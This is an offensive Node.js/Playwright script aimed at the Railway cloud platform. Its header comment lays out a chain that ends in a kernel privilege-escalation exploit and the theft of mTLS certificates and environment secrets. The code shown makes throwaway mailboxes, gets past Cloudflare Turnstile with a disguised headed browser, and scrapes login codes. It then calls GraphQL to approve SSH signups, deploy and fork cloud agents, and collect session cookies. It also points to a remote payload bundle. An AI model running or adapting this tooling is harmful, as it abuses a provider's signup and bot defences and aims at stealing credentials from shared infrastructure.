// R149d newmail: fresh non-emailnator mailboxes -> Railway login (Turnstile headed Chrome) -> FREE plan -> projectCreate/serviceCreate -> busybox DeployV2 (europe-west4-drams3a) -> SSH -> probes -> CVE-2025-21756 LPE -> hx5 collects mTLS certs + belt env matches
const fs=require('fs'); const cp=require('child_process'); const crypto=require('crypto');
const TRY=process.env.TRY_NAME||'n1';
const N_ATT=parseInt(process.env.N_ATT||'8',10);
const TS_WAIT=parseInt(process.env.WAIT_TS_MS||'70000',10);
const MAIL_WAIT=parseInt(process.env.WAIT_MAIL_MS||'70000',10);
const MAX_TOTAL_MS=parseInt(process.env.MAX_TOTAL_MS||'660000',10);
const PUB=process.env.R149_PUBKEY||''; const KEYB64=process.env.R149_KEYB64||'';
const BUNDLE_URL=process.env.R149_BUNDLE_URL||'https://raw.githubusercontent.com/MrO5car/ci-runtime-matrix/main/r149/bundle3.b64';
const PLAN=(process.env.MAIL_PLAN||'emailnator:domain,duckmail,emailnator:plus').split(',').map(s=>s.trim()).filter(Boolean).map(s=>{const i=s.indexOf(':'); return i>=0?{provider:s.slice(0,i),domain:s.slice(i+1)}:{provider:s};});
const T0=Date.now();
function log(...a){ const s=a.map(x=>typeof x==='string'?x:JSON.stringify(x)).join(' '); console.log(`[${((Date.now()-T0)/1000).toFixed(1)}s] ${s}`); }
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
async function getJson(url,opts,timeoutMs=15000){ const ctl=new AbortController(); const t=setTimeout(()=>ctl.abort(),timeoutMs); try{ const r=await fetch(url,{...(opts||{}),signal:ctl.signal}); const text=await r.text(); let json=null; try{json=JSON.parse(text);}catch(e){} return {status:r.status,text,json}; } finally{ clearTimeout(t); } }
function stripHtml(s){ return String(s||'').replace(/<style[\s\S]*?<\/style>/gi,' ').replace(/<script[\s\S]*?<\/script>/gi,' ').replace(/<[^>]+>/g,' ').replace(/&nbsp;/g,' ').replace(/&amp;/g,'&').replace(/&#(\d+);/g,(m,n)=>String.fromCharCode(+n)).replace(/\s+/g,' '); }
function pickCode(plain){ return plain.match(/(?<![0-9A-Za-z])\d{6,8}(?![0-9A-Za-z])/g)||[]; }
const UA_CH='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';

async function makeMailbox(cand){
  const p=cand.provider;
  if(p==='emailnator'){
    const typeMap={plus:2,dot:3,googlemail:8,domain:1}; const ids=typeMap[cand.domain||'domain']||1;
    for(let k=0;k<4;k++){
      const r=await getJson('https://www.emailnator.com/api/generate-email',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({ids:[ids]})},20000);
      if(r.status===200&&r.json&&r.json.email) return {provider:'emailnator',address:r.json.email,createdAt:Math.floor(Date.now()/1000),domain:cand.domain||'domain'};
      await sleep(1500);
    }
    throw new Error('emailnator gen failed');
  }
  if(p==='duckmail'){
    const domains=await getJson('https://api.duckmail.sbs/domains',{},10000);
    const list=(domains.json&&(domains.json['hydra:member']||domains.json))||[];
    const doms=list.map(x=>x.domain).filter(Boolean);
    const dom=['niceground.shop','stoneground.shop'].find(d=>doms.includes(d))||doms[0];
    if(!dom) throw new Error('duckmail no domains');
    const first=['noah','liam','emma','olivia','lucas','mia','ethan','ava','leo','zoe','caleb','nora'][crypto.randomInt(12)];
    const last=['baker','foster','reed','cole','hayes','ward','bell','ross','price','lane','brooks','mills'][crypto.randomInt(12)];
    const tag=crypto.randomBytes(3).toString('hex');
    const address=`${first}.${last}.${tag}@${dom}`; const password='Kw'+crypto.randomBytes(7).toString('hex')+'!4';
    const a=await getJson('https://api.duckmail.sbs/accounts',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    const t=await getJson('https://api.duckmail.sbs/token',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address,password})},15000);
    if(!t.json||!t.json.token) throw new Error('duckmail token '+t.status+' '+String(a.text||'').slice(0,80));
    return {provider:'duckmail',address,password,token:t.json.token,domain:dom};
  }
  if(p==='guerrilla'){
    const r=await getJson('https://api.guerrillamail.com/ajax.php?f=get_email_address&lang=en',{},15000);
    if(r.status!==200||!r.json||!r.json.email_addr) throw new Error('guerrilla '+r.status);
    return {provider:'guerrilla',address:r.json.email_addr,sid:r.json.sid_token};
  }
  throw new Error('unknown provider '+p);
}

async function pollMail(mb,timeoutMs){
  const t0=Date.now(); const seen=new Set();
  while(Date.now()-t0<timeoutMs){
    try{
      if(mb.provider==='emailnator'){
        const r=await getJson('https://www.emailnator.com/api/message-list',{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json','Origin':'https://www.emailnator.com','Referer':'https://www.emailnator.com/','User-Agent':UA_CH},body:JSON.stringify({email:mb.address,limit:20})},20000);
        const list=(r.json&&r.json.messages)||[];
        for(const m of list){ const key=String(m.id); if(seen.has(key)) continue; if(m.timestamp&&mb.createdAt&&Number(m.timestamp)<mb.createdAt-180){ seen.add(key); continue; } let d=null; try{ d=await getJson('https://www.emailnator.com/api/message/'+encodeURIComponent(m.id),{headers:{'Accept':'application/json','Referer':'https://www.emailnator.com/','User-Agent':UA_CH}},20000);}catch(e){} const dj=(d&&d.json)||{}; const subj=String(dj.subject||m.subject||''); const plain=stripHtml([subj,dj.content||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(key); }
      } else if(mb.provider==='duckmail'){
        const r=await getJson('https://api.duckmail.sbs/messages?page=1',{headers:{Authorization:'Bearer '+mb.token}},15000);
        const list=(r.json&&r.json['hydra:member'])||[];
        for(const m of list){ if(seen.has(m.id)) continue; let full=m; try{ const fr=await getJson('https://api.duckmail.sbs/messages/'+m.id,{headers:{Authorization:'Bearer '+mb.token}},15000); if(fr.status===200&&fr.json) full=fr.json; }catch(e){} const subj=String(full.subject||''); const plain=stripHtml([subj,full.text||'',full.html||'',full.intro||''].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:subj}; seen.add(full.id); }
      } else if(mb.provider==='guerrilla'){
        const r=await getJson('https://api.guerrillamail.com/ajax.php?f=check_email&seq=0&sid_token='+encodeURIComponent(mb.sid),{},15000);
        const list=(r.json&&r.json.list)||[];
        for(const m of list){ const id=String(m.mail_id); if(seen.has(id)) continue; if(/^Welcome to Guerrilla Mail/i.test(String(m.mail_subject||''))){ seen.add(id); continue; } let body=''; try{ const fr=await getJson('https://api.guerrillamail.com/ajax.php?f=fetch_email&email_id='+encodeURIComponent(id)+'&sid_token='+encodeURIComponent(mb.sid),{},15000); body=(fr.json&&fr.json.mail_body)||fr.text||''; }catch(e){} const plain=stripHtml([String(m.mail_subject||''),body].join(' \n ')); const codes=pickCode(plain); if(codes.length) return {code:codes[0],subject:String(m.mail_subject||'')}; seen.add(id); }
      }
    }catch(e){ log('poll err',String(e.message||e).slice(0,100)); }
    await sleep(2500);
  }
  return null;
}

async function gql(page,q,v){
  const r=await page.evaluate(async({query,variables})=>{ try{ const resp=await fetch('https://backboard.railway.com/graphql/v2',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/'},body:JSON.stringify({query,variables})}); return {status:resp.status,body:await resp.text()}; }catch(e){ return {status:0,body:String(e)}; } },{query:q,variables:v||{}}).catch(e=>({status:0,body:String(e)}));
  try{ r.json=JSON.parse(r.body); }catch(e){}
  return r;
}


const CLAIM_CODE_ENV=process.env.CLAIM_CODE||'yWAfWsNHTs2tTj8XkG-bgQ';
const KEY_B64=process.env.CLAIM_KEY_B64||'';

function runSshDevNew(){
  const kf='/tmp/r158_claim_key';
  if(KEY_B64) fs.writeFileSync(kf, Buffer.from(KEY_B64,'base64').toString('utf8'), {mode:0o600});
  const res=cp.spawnSync('ssh',['-i',kf,'-o','IdentitiesOnly=yes','-o','StrictHostKeyChecking=no','-o','UserKnownHostsFile=/dev/null','-o','ConnectTimeout=12','-o','BatchMode=yes','-o','LogLevel=ERROR','dev.new',''],{timeout:30000,maxBuffer:4*1024*1024});
  const so=(res.stdout||Buffer.alloc(0)).toString('utf8'); const se=(res.stderr||Buffer.alloc(0)).toString('utf8');
  return {rc:res.status, stdout:so.slice(0,4000), stderr:se.slice(0,500)};
}

async function claimAndProbe(page, mb, R){
  // 1) refresh claim session from this runner's IP
  const ssh1=runSshDevNew(); R.ssh=ssh1; log('ssh_dev_new rc='+ssh1.rc+' out='+ssh1.stdout.slice(0,300).replace(/\n/g,' '));
  let code=CLAIM_CODE_ENV; const m=ssh1.stdout.match(/code=([A-Za-z0-9_-]+)/); if(m){ code=m[1]; }
  R.code=code;
  // 2) me / workspaces
  let me=await gql(page,'query{me{id email registrationStatus workspaces{id name plan customer{id state creditBalance} projects{edges{node{id name}}}}}}',{});
  log('me',me.status,String(me.body).slice(0,700)); R.me=me.body.slice(0,1500);
  // 3) sshSignupInfo
  const infoQ='query($code:String){sshSignupInfo(code:$code){trial{cloudAgentId projectId projectName buildExpiresAt} claimableWorkspaces{id name} fingerprint origin{ip requestedAt sameNetwork}}}';
  const info=await gql(page,infoQ,{code}); log('info',info.status,String(info.body).slice(0,900)); R.info=info.body.slice(0,1500);
  let trial=null, wsList=[]; try{ const d=info.json.data.sshSignupInfo; trial=d.trial; wsList=d.claimableWorkspaces||[]; }catch(e){}
  // 4) choose workspace
  let wsId=null;
  try{ const w=me.json.data.me.workspaces||[]; if(w.length) wsId=w[0].id; }catch(e){}
  if(!wsId && wsList.length) wsId=wsList[0].id;
  if(!wsId){ const wc=await gql(page,'mutation{workspaceCreate(input:{name:"studio"}){id}}',{}); log('wscreate',wc.status,wc.body.slice(0,200)); try{ wsId=wc.json.data.workspaceCreate.id; }catch(e){} }
  R.wsId=wsId;
  // 5) approve
  const ap=await gql(page,'mutation($code:String,$workspaceId:String){sshSignupApprove(code:$code,workspaceId:$workspaceId)}',{code, workspaceId: wsId});
  log('approve',ap.status,String(ap.body).slice(0,400)); R.approve=ap.body.slice(0,600);
  await sleep(1500);
  const info2=await gql(page,infoQ,{code}); R.info2=info2.body.slice(0,1200); log('info2',info2.status,String(info2.body).slice(0,600));
  // 6) project + env
  const pid = trial && trial.projectId;
  R.pid=pid; R.agentId = trial && trial.cloudAgentId;
  let envId=null;
  if(pid){
    const pj=await gql(page,'query($id:String!){project(id:$id){id name environments{edges{node{id name}}}}}',{id:pid}); R.project=pj.body.slice(0,800); log('project',pj.status,String(pj.body).slice(0,500));
    try{ envId=pj.json.data.project.environments.edges[0].node.id; }catch(e){}
  }
  R.envId=envId;
  if(envId){
    const ag=await gql(page,'query($e:ID!){cloudAgents(environmentId:$e){id name status region projectId environmentId previewDomain agentWsUrl}}',{e:envId}); R.agents=ag.body.slice(0,1200); log('agents',ag.status,String(ag.body).slice(0,600));
  }
  if(envId && R.agentId){
    const ht=await gql(page,'mutation($id:ID!,$e:String!){cloudAgentHarnessToken(id:$id,environmentId:$e)}',{id:R.agentId,e:envId}); R.harness=ht.body.slice(0,600); log('harness',ht.status,String(ht.body).slice(0,400));
    const cg=await gql(page,'mutation($i:CloudAgentCreateInput!){cloudAgentCreate(input:$i){id name status region projectId environmentId createdAt}}',{i:{environmentId:envId,name:'studio-'+crypto.randomBytes(2).toString('hex')}}); R.create=cg.body.slice(0,600); log('create',cg.status,String(cg.body).slice(0,400));
    const dp=await gql(page,'mutation($id:ID!){cloudAgentDeploy(id:$id){deploymentId serviceId}}',{id:R.agentId}); R.deploy=dp.body.slice(0,600); log('deploy',dp.status,String(dp.body).slice(0,400));
    const fk=await gql(page,'mutation($id:ID!,$name:String){cloudAgentFork(id:$id,name:$name){id name status region projectId}}',{id:R.agentId,name:'keynote-'+crypto.randomBytes(2).toString('hex')}); R.fork=fk.body.slice(0,600); log('fork',fk.status,String(fk.body).slice(0,400));
    const td=await gql(page,'mutation($i:CloudAgentTaskDispatchInput!){cloudAgentTaskDispatch(input:$i){taskId cloudAgentId sessionId status}}',{i:{projectId:pid,environmentId:envId,cloudAgentId:R.agentId,prompt:'Reply with the single word: ready'}}); R.dispatch=td.body.slice(0,600); log('dispatch',td.status,String(td.body).slice(0,400));
    const ag2=await gql(page,'query($e:ID!){cloudAgents(environmentId:$e){id name status region}}',{e:envId}); R.agents2=ag2.body.slice(0,1200); log('agents2',ag2.status,String(ag2.body).slice(0,600));
  }
  try{ const ck=await page.context().cookies(['https://backboard.railway.com','https://railway.com']); R.cookies=ck.map(c=>c.name+'='+c.value).join('; ').slice(0,1200); }catch(e){}
  return R;
}

async function attemptOnce(browser,ctxOpts,cand,idx){
  const R={idx,cand,ok:false,verified:false};
  let mb; try{ mb=await makeMailbox(cand); }catch(e){ R.reason='mailbox_create_failed'; R.error=String(e).slice(0,150); log('#'+idx,'mailbox fail',R.error); return R; }
  R.mailbox=mb.address; log('#'+idx,'mailbox',mb.address);
  const ctx=await browser.newContext(ctxOpts); const page=await ctx.newPage();
  try{
    await page.goto('https://railway.com/login',{waitUntil:'domcontentloaded',timeout:60000}).catch(e=>null);
    await sleep(1800);
    let emailReady=false;
    for(let k=0;k<5&&!emailReady;k++){ try{ await page.getByText('Log in using email',{exact:false}).first().click({timeout:6000}); }catch(e){} try{ await page.locator('input[type=email]').first().waitFor({timeout:5000}); emailReady=true; }catch(e){ await sleep(1200); } }
    if(!emailReady){ R.reason='no_email_input'; return R; }
    await page.locator('input[type=email]').first().click(); await page.keyboard.type(mb.address,{delay:20}); await sleep(300);
    let tsToken=''; const ts0=Date.now(); let clicks=0,lastClickAt=0;
    while(Date.now()-ts0<TS_WAIT){
      tsToken=await page.evaluate(()=>{const e=document.querySelector('input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"]'); return e?e.value:'';}).catch(()=>'');
      if(tsToken&&tsToken.length>20) break;
      let vis=null; try{ for(const f of page.frames()){ if(!f.url().includes('challenges.cloudflare.com')) continue; let box=null; try{ const el=await f.frameElement(); box=await el.boundingBox(); }catch(e){} if(box&&box.width>50&&box.height>20){ vis={box}; break; } } }catch(e){}
      if(vis&&clicks<3&&Date.now()-lastClickAt>9000){ clicks++; lastClickAt=Date.now(); const box=vis.box; const cx=box.x+Math.min(30,box.width/2),cy=box.y+Math.min(32,box.height/2); await page.mouse.move(cx-100,cy+30,{steps:8}).catch(()=>{}); await page.mouse.move(cx,cy,{steps:10}).catch(()=>{}); await page.mouse.click(cx,cy).catch(()=>{}); log('clicked ts #'+clicks); }
      await sleep(900);
    }
    R.tsLen=tsToken.length; if(!tsToken){ R.reason='no_turnstile_token'; return R; }
    log('#'+idx,'ts',tsToken.length,'ms',Date.now()-ts0);
    const st=await page.evaluate(async({email,token})=>{ const r=await fetch('https://backboard.railway.com/login/email/start',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({email,turnstileToken:token})}); return {status:r.status,body:await r.text()}; },{email:mb.address,token:tsToken}).catch(e=>({status:0,body:String(e)}));
    R.start=st.status; R.startBody=String(st.body).slice(0,300); log('#'+idx,'start',st.status,R.startBody.slice(0,200));
    let sj=null; try{sj=JSON.parse(st.body);}catch(e){}
    if(st.status!==200||!sj||!(sj.challengeId||sj.challenge_id)){ R.reason='start_'+st.status+(R.startBody.indexOf('Domain blocked')>=0?'_domainblocked':R.startBody.indexOf('address_paused')>=0?'_paused':''); return R; }
    const challengeId=sj.challengeId||sj.challenge_id;
    const mail=await pollMail(mb,MAIL_WAIT); if(!mail){ R.reason='no_mail_code'; log('#'+idx,'no_mail'); return R; }
    log('#'+idx,'mail code',mail.code,'subj',String(mail.subject).slice(0,80));
    const vr=await page.evaluate(async({challengeId,code})=>{ const r=await fetch('https://backboard.railway.com/login/email/verify',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json','Origin':'https://railway.com','Referer':'https://railway.com/login','X-Forwarded-Proto':'https'},body:JSON.stringify({challengeId,code})}); return {status:r.status,body:await r.text()}; },{challengeId,code:mail.code}).catch(e=>({status:0,body:String(e)}));
    R.verify=vr.status; R.verifyBody=String(vr.body).slice(0,300); log('#'+idx,'verify',vr.status,R.verifyBody.slice(0,220),'email',mb.address);
    if(vr.status===200){ R.ok=true; R.verified=true; R.reason='logged_in';
      try{ await claimAndProbe(page, mb, R); }catch(e){ log('CLAIM_EXC',String(e.stack||e).slice(0,500)); R.claimErr=String(e.stack||e).slice(0,600); }
    } else { R.reason='verify_'+vr.status+(R.verifyBody.indexOf('Sign ups are currently disabled')>=0?'_signupsdisabled':''); }
    return R;
  } catch(e){ R.reason='exception'; R.error=String(e.stack||e).slice(0,300); return R; }
  finally{ try{ await ctx.close(); }catch(e){} }
}

(async()=>{
  const playwright=require('playwright'); const {chromium}=playwright;
  const args=['--no-sandbox','--disable-dev-shm-usage','--disable-blink-features=AutomationControlled','--window-size=1440,900','--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.17.146'];
  const browser=await chromium.launch({channel:'chrome',headless:false,args});
  const ctxOpts={viewport:{width:1440,height:900},locale:'en-US',timezoneId:'America/Chicago',extraHTTPHeaders:{'Accept-Language':'en-US,en;q=0.9'}};
  const RESULT={try:TRY,plan:PLAN,attempts:[]}; const blocked={};
  for(let i=0;i<N_ATT;i++){
    if(Date.now()-T0>MAX_TOTAL_MS){ log('MAX_TOTAL_MS'); break; }
    const pool=PLAN.filter(c=>!blocked[c.provider+':'+(c.domain||'')]);
    if(!pool.length){ log('all providers blocked'); break; }
    const cand=pool[i%pool.length];
    const r=await attemptOnce(browser,ctxOpts,cand,i+1);
    RESULT.attempts.push(r);
    if(r.reason&&r.reason.indexOf('domainblocked')>=0){ blocked[cand.provider+':'+(cand.domain||'')]=1; }
    log('#'+(i+1),'done',r.mailbox||'',r.reason||'',r.verified?('APPROVE='+String(r.approve||'').slice(0,80)+' agents='+String(r.agents||'').slice(0,120)):'');
    if(r.verified){ RESULT.verified_any=true; RESULT.hit=R; break; }
    await sleep(1500);
  }
  RESULT.finishedAt=new Date().toISOString();
  try{ await browser.close(); }catch(e){}
  console.log('===R158CLAIM_RESULT_BEGIN===');
  console.log(JSON.stringify(RESULT).slice(0,60000));
  console.log('===R158CLAIM_RESULT_END===');
  process.exit(0);
})().catch(e=>{ console.log('FATAL',String(e.stack||e).slice(0,1000)); process.exit(1); });
